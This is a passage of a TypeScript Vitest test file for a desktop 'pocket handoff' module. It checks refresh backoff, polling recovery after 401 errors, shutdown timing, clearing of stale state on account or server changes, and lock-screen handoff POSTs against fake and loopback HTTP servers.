    for (let i = 0; i < expectedBackoffs.length; i += 1) {
      const expected = expectedBackoffs[i]!;
      const backoffLogs = f.logs.filter(
        (l) => l.event === "pocket_handoff.refresh_backoff",
      );
      expect(backoffLogs[i]?.fields).toEqual({
        consecutive_failures: i + 1,
        backoff_ms: expected,
      });

      // Background/event refreshes within backoff window are suppressed.
      const before = inboxCalls;
      now += expected - 1;
      await f.module.refreshIfStale(0);
      f.bus.emit("runtime.activity", 1);
      f.setStatus({ tone: "busy", label: "Busy", running: 1 });
      await Promise.resolve();
      expect(inboxCalls).toBe(before);

      // Crossing backoff window allows next background attempt.
      if (i + 1 < expectedBackoffs.length) {
        now += 1;
        failStatus = i === 1 ? 429 : 503;
        await f.module.refreshIfStale(0);
        expect(inboxCalls).toBe(before + 1);
      }
    }

    // Jitter check with random() = 0 resets cleanly via offline -> online reconnect.
    randValue = 0;
    f.setStatus({ tone: "offline", label: "Offline", running: 0 });
    const beforeReconnect = inboxCalls;
    f.setStatus({ tone: "online", label: "Online", running: 0 });
    await vi.waitFor(() => expect(inboxCalls).toBe(beforeReconnect + 1));
    const latestBackoff = f.logs
      .filter((l) => l.event === "pocket_handoff.refresh_backoff")
      .at(-1);
    expect(latestBackoff?.fields).toEqual({
      consecutive_failures: 1,
      backoff_ms: 8_000,
    });

    // server.changed resets backoff immediately.
    const beforeServer = inboxCalls;
    f.config.update({ serverUrl: "http://127.0.0.1:4311" });
    f.bus.emit("server.changed", "http://127.0.0.1:4311");
    await vi.waitFor(() => expect(inboxCalls).toBe(beforeServer + 1));
    expect(
      f.logs.filter((l) => l.event === "pocket_handoff.refresh_backoff").at(-1)
        ?.fields?.consecutive_failures,
    ).toBe(1);

    // Explicit refreshNow() resets backoff and recovery clears backoff completely.
    failStatus = 200;
    await f.module.refreshNow();
    const afterRecovery = inboxCalls;
    await f.module.refreshIfStale(0);
    expect(inboxCalls).toBe(afterRecovery + 1);

    await f.host.stop("quit");
  });

  it("re-arms periodic polling cleanly when manual refreshNow() recovers from 401", async () => {
    vi.useFakeTimers();
    let status = 401;
    let inboxCalls = 0;
    const fetcher: typeof fetch = vi.fn(async (input) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) {
        inboxCalls += 1;
        return status === 200
          ? jsonResponse(emptyInbox())
          : new Response(null, { status });
      }
      if (url.includes("/room-activity")) {
        return status === 200
          ? jsonResponse({})
          : new Response(null, { status });
      }
      return jsonResponse({});
    });

    const f = await createReliabilityFixture({
      fetcher,
      pollIntervalMs: 5_000,
      minRefreshGapMs: 0,
    });
    await vi.advanceTimersByTimeAsync(0);
    expect(inboxCalls).toBe(1);

    // Polling is paused during auth backoff.
    await vi.advanceTimersByTimeAsync(15_000);
    expect(inboxCalls).toBe(1);

    // Manual reauth recovers -> periodic polling resumes.
    status = 200;
    await f.module.refreshNow();
    expect(inboxCalls).toBe(2);

    await vi.advanceTimersByTimeAsync(5_000);
    expect(inboxCalls).toBe(3);

    await f.host.stop("quit");
  });

  it("stop() settles in < 100ms during hanging ensureDropTargets() and handoff POST and emits zero pocket-handoff.updated after stop begins", async () => {
    let handoffStarted!: () => void;
    const handoffReady = new Promise<void>((r) => {
      handoffStarted = r;
    });
    let resolveLateInbox!: (res: Response) => void;
    let firstInbox = true;

    const fetcher: typeof fetch = vi.fn(async (input, init) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) {
        if (firstInbox) {
          firstInbox = false;
          return jsonResponse({
            ...emptyInbox(),
            decisions: [makePendingDecision("dec-1", "room-1")],
          });
        }
        return new Promise<Response>((resolve) => {
          resolveLateInbox = resolve;
        });
      }
      if (url.includes("/another-me")) {
        return new Promise<Response>((_, reject) => {
          init?.signal?.addEventListener("abort", () =>
            reject(new DOMException("Aborted", "AbortError")),
          );
        });
      }
      if (url.includes("/v0/me/desktop/handoff-state")) {
        handoffStarted();
        return new Promise<Response>((_, reject) => {
          init?.signal?.addEventListener("abort", () =>
            reject(new DOMException("Aborted", "AbortError")),
          );
        });
      }
      return jsonResponse({});
    });

    const f = await createReliabilityFixture({
      fetcher,
      inboxTimeoutMs: 5_000,
      handoffTimeoutMs: 5_000,
      minRefreshGapMs: 60_000,
    });
    await vi.waitFor(() =>
      expect(f.module.snapshot().needsYouItems).toHaveLength(1),
    );

    const targetsPromise = f.module.ensureDropTargets();
    f.screenLock.emit("lock-screen");
    await handoffReady;
    const lateRefresh = f.module.refreshNow();

    let updatedAfterStop = 0;
    f.bus.on("pocket-handoff.updated", () => {
      updatedAfterStop += 1;
    });

    const stopStart = Date.now();
    await f.host.stop("quit");
    const stopElapsed = Date.now() - stopStart;

    expect(stopElapsed).toBeLessThan(100);
    expect(await targetsPromise).toEqual([]);
    resolveLateInbox?.(
      jsonResponse({
        ...emptyInbox(),
        decisions: [makePendingDecision("dec-late", "room-late")],
      }),
    );
    await lateRefresh;
    expect(updatedAfterStop).toBe(0);
  });

  it("clears stale decisions and drop targets on ownerActorId drift, server.changed, and confirmed 401 and fences late responses", async () => {
    let now = 1_700_000_000_000;
    let activeActor = "actor-a";
    let holdOldTargets = false;
    let oldTargetsInFlight = false;
    let releaseOldTargets!: () => void;
    let holdOldRefresh = false;
    let oldRefreshInFlight = false;
    let releaseOldRefresh!: () => void;
    let coreStatus = 200;

    const fetcher: typeof fetch = vi.fn(async (input) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) {
        if (holdOldRefresh) {
          oldRefreshInFlight = true;
          await new Promise<void>((r) => {
            releaseOldRefresh = r;
          });
          return jsonResponse({
            ...emptyInbox(),
            decisions: [makePendingDecision("dec-stale-actor-a", "room-a")],
          });
        }
        if (coreStatus !== 200) {
          return new Response(null, { status: coreStatus });
        }
        return jsonResponse({
          ...emptyInbox(),
          decisions: [makePendingDecision(`dec-${activeActor}`, "room-1")],
        });
      }
      if (url.includes("/another-me")) {
        if (holdOldTargets) {
          oldTargetsInFlight = true;
          await new Promise<void>((r) => {
            releaseOldTargets = r;
          });
          return jsonResponse({ room_id: "room-stale-a" });
        }
        return jsonResponse({ room_id: `room-am-${activeActor}` });
      }
      if (url.includes("/rooms")) {
        return jsonResponse({
          items: [
            { id: `room-am-${activeActor}`, name: activeActor, kind: "direct" },
          ],
          page: { has_more: false },
        });
      }
      return jsonResponse({});
    });

    const f = await createReliabilityFixture({ fetcher, now: () => now });
    await vi.waitFor(() => {
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
        "dec-actor-a",
      );
      expect(f.module.snapshot().dropTargets[0]?.roomId).toBe(
        "room-am-actor-a",
      );
    });

    // 1. ownerActorId drift via computer.changed clears immediately and fences old in-flight responses.
    now += 61_000;
    holdOldTargets = true;
    holdOldRefresh = true;
    const oldTargetsP = f.module.ensureDropTargets();
    const oldRefreshP = f.module.refreshNow();
    await vi.waitFor(() => {
      expect(oldTargetsInFlight).toBe(true);
      expect(oldRefreshInFlight).toBe(true);
    });

    activeActor = "actor-b";
    holdOldTargets = false;
    holdOldRefresh = false;
    f.config.update({ ownerActorId: "actor-b" });
    f.bus.emit("computer.changed", COMPUTER);

    expect(f.module.snapshot().needsYouItems).toEqual([]);
    expect(f.module.snapshot().dropTargets).toEqual([]);

    releaseOldTargets();
    releaseOldRefresh();
    expect(await oldTargetsP).toEqual([]);
    await oldRefreshP;

    await vi.waitFor(() => {
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
        "dec-actor-b",
      );
      expect(f.module.snapshot().dropTargets[0]?.roomId).toBe(
        "room-am-actor-b",
      );
    });

    // 2. server.changed clears stale account-scoped state immediately.
    activeActor = "server-b";
    f.config.update({ serverUrl: "http://127.0.0.1:4399" });
    f.bus.emit("server.changed", "http://127.0.0.1:4399");
    expect(f.module.snapshot().needsYouItems).toEqual([]);
    expect(f.module.snapshot().dropTargets).toEqual([]);
    await vi.waitFor(() => {
      expect(f.module.snapshot().needsYouItems[0]?.decisionId).toBe(
        "dec-server-b",
      );
      expect(f.module.snapshot().dropTargets[0]?.roomId).toBe(
        "room-am-server-b",
      );
    });

    // 3. Confirmed core 401 clears stale decisions & drop targets immediately.
    coreStatus = 401;
    await f.module.refreshNow();
    expect(f.module.snapshot().needsYouItems).toEqual([]);
    expect(f.module.snapshot().dropTargets).toEqual([]);
    expect(f.module.snapshot().authenticated).toBe(false);

    await f.host.stop("quit");
  });

  it("aborts cross-server locked POST so unlock on Server B never posts unlocked, while preserving same-session serialization and gateway-only computer.changed", async () => {
    const handoffCalls: { url: string; state: string; aborted: boolean }[] = [];
    let holdLockedPost = true;
    let releaseLockedPost!: () => void;

    const fetcher: typeof fetch = vi.fn(async (input, init) => {
      const url = String(input);
      if (url.includes("/inbox/needs-you")) {
        return jsonResponse({
          ...emptyInbox(),
          decisions: [makePendingDecision("dec-1", "room-1")],
        });
      }
      if (url.includes("/v0/me/desktop/handoff-state")) {
        const parsed = JSON.parse(requestBodyText(init?.body)) as {
          state: string;
        };
        const record = { url, state: parsed.state, aborted: false };
        handoffCalls.push(record);
        if (parsed.state === "locked" && holdLockedPost) {
          await new Promise<void>((resolve, reject) => {
            releaseLockedPost = resolve;
            init?.signal?.addEventListener("abort", () => {
              record.aborted = true;
              reject(new DOMException("Aborted", "AbortError"));
            });
          });
        }
        return jsonResponse({ handoff_triggered: true });
      }
      return jsonResponse({});
    });

    const f = await createReliabilityFixture({
      fetcher,
      config: { serverUrl: "http://127.0.0.1:4310" },
      minRefreshGapMs: 60_000,
    });
    await vi.waitFor(() =>
      expect(f.module.snapshot().needsYouItems).toHaveLength(1),
    );

    // Part A: Cross-server switch while locked POST to Server A is in flight.
    f.screenLock.emit("lock-screen");
    await vi.waitFor(() => expect(handoffCalls).toHaveLength(1));
    expect(handoffCalls[0]?.url).toContain("4310");
    expect(handoffCalls[0]?.state).toBe("locked");

    f.config.update({ serverUrl: "http://127.0.0.1:4320" });
    f.bus.emit("server.changed", "http://127.0.0.1:4320");
    expect(handoffCalls[0]?.aborted).toBe(true);

    f.screenLock.emit("unlock-screen");
    await new Promise((r) => setTimeout(r, 30));
    expect(
      handoffCalls.filter(
        (c) => c.url.includes("4320") && c.state === "unlocked",
      ),
    ).toEqual([]);

    // Wait for Server B initial refresh after unlock.
    await vi.waitFor(() =>
      expect(f.module.snapshot().needsYouItems).toHaveLength(1),
    );

    // Part B: Same-session locked -> unlocked serializes cleanly without aborting locked POST.
    handoffCalls.length = 0;
    holdLockedPost = true;
    f.screenLock.emit("lock-screen");
    await vi.waitFor(() => expect(handoffCalls).toHaveLength(1));
    f.screenLock.emit("unlock-screen");
    await new Promise((r) => setTimeout(r, 15));
    expect(handoffCalls[0]?.aborted).toBe(false);
    releaseLockedPost();
    await vi.waitFor(() => expect(handoffCalls).toHaveLength(2));
    expect(handoffCalls.map((c) => c.state)).toEqual(["locked", "unlocked"]);

    // Part C: Gateway-only computer.changed and brief offline->online preserve active lock handoff.
    handoffCalls.length = 0;
    holdLockedPost = false;
    f.screenLock.emit("lock-screen");
    await vi.waitFor(() => expect(handoffCalls).toHaveLength(1));
    f.bus.emit("computer.changed", COMPUTER);
    f.setStatus({ tone: "offline", label: "Offline", running: 0 });
    f.setStatus({ tone: "online", label: "Online", running: 0 });
    f.screenLock.emit("unlock-screen");
    await vi.waitFor(() => expect(handoffCalls).toHaveLength(2));
    expect(handoffCalls.map((c) => c.state)).toEqual(["locked", "unlocked"]);

    await f.host.stop("quit");
  });

  it("real loopback HTTP: multi-wave /background-tasks verification never delays lock-screen handoff beyond lockRefreshTimeoutMs while normal refreshes verify Power Awake leases", async () => {
    let backgroundTaskCalls = 0;
    const handoffPosts: { state: string; active_count?: number }[] = [];
    const rooms = ["r1", "r2", "r3", "r4", "r5", "r6"];

    const server = await startLoopbackServer((req, res) => {
      const url = req.url ?? "";
      if (url.includes("/inbox/needs-you")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify(emptyInbox()));
        return;
      }
      if (url.includes("/room-activity")) {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(
          JSON.stringify({
            running_room_ids: rooms,
            running_tasks: rooms.map((roomId, idx) => ({
              task_id: `t-${String(idx + 1)}`,
              title: `Task ${String(idx + 1)}`,
              origin_room_id: roomId,
              status: "running",
            })),
            failed_rooms: [],
          }),
        );
        return;
      }
      if (url.includes("/background-tasks")) {
        backgroundTaskCalls += 1;
        const match = /\/v0\/rooms\/(r\d+)\/background-tasks/u.exec(url);
        const idx = match ? Number(match[1]!.slice(1)) : 1;
        const timer = setTimeout(() => {
          if (!res.destroyed) {
            res.writeHead(200, { "content-type": "application/json" });
            res.end(
              JSON.stringify({
                items: [{ id: `t-${String(idx)}`, status: "running" }],
              }),
            );
          }
        }, 250);
        res.on("close", () => clearTimeout(timer));
        return;
      }
      if (url.includes("/v0/me/desktop/handoff-state")) {
        let raw = "";
        req.on("data", (chunk: Buffer) => {
          raw += chunk.toString("utf8");
        });
        req.on("end", () => {
          handoffPosts.push(
            JSON.parse(raw) as { state: string; active_count?: number },
          );
          res.writeHead(200, { "content-type": "application/json" });
          res.end(JSON.stringify({ handoff_triggered: true }));
        });
        return;
      }
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ items: [], page: { has_more: false } }));
    });

    try {
      let now = 1_700_000_000_000;
      const f = await createReliabilityFixture({
        config: {
          serverUrl: server.url,
          powerAwake: {
            mode: "prevent-app-suspension",
            pauseOnLowBattery: true,
          },
        },
        inboxTimeoutMs: 2_000,
        lockRefreshTimeoutMs: 200,
        minRefreshGapMs: 1_000,
        now: () => now,
      });

      // 1. Normal refresh completes full multi-wave Power Awake verification (all 6 tasks).
      await f.module.refreshNow();
      expect(f.module.powerAwakeActivity().remoteActiveRunIds).toHaveLength(6);
      expect(backgroundTaskCalls).toBe(6);

      // 2. Lock-screen starting its own refresh skips /background-tasks completely and dispatches quickly.
      backgroundTaskCalls = 0;
      handoffPosts.length = 0;
      now += 5_000;
      const lock1Start = Date.now();
      f.screenLock.emit("lock-screen");
      await vi.waitFor(() => expect(handoffPosts).toHaveLength(1));
      expect(Date.now() - lock1Start).toBeLessThan(200);
      expect(backgroundTaskCalls).toBe(0);
      expect(handoffPosts[0]?.state).toBe("locked");
      expect(handoffPosts[0]?.active_count).toBe(6);

      // Unlock and let normal refresh kick off multi-wave /background-tasks verification (> 500ms).
      f.screenLock.emit("unlock-screen");
      await vi.waitFor(() => expect(handoffPosts).toHaveLength(2));
      await vi.waitFor(() => expect(backgroundTaskCalls).toBeGreaterThan(0));

      // 3. Lock-screen firing while normal refresh is mid-verification dispatches immediately without waiting for 500ms+ verification waves.
      now += 5_000;
      handoffPosts.length = 0;
      const lock2Start = Date.now();
      f.screenLock.emit("lock-screen");
      await vi.waitFor(() => expect(handoffPosts).toHaveLength(1));
      expect(Date.now() - lock2Start).toBeLessThan(200);
      expect(handoffPosts[0]?.state).toBe("locked");
      expect(handoffPosts[0]?.active_count).toBe(6);

      await f.host.stop("quit");
    } finally {
      await server.close();
    }
  });
});
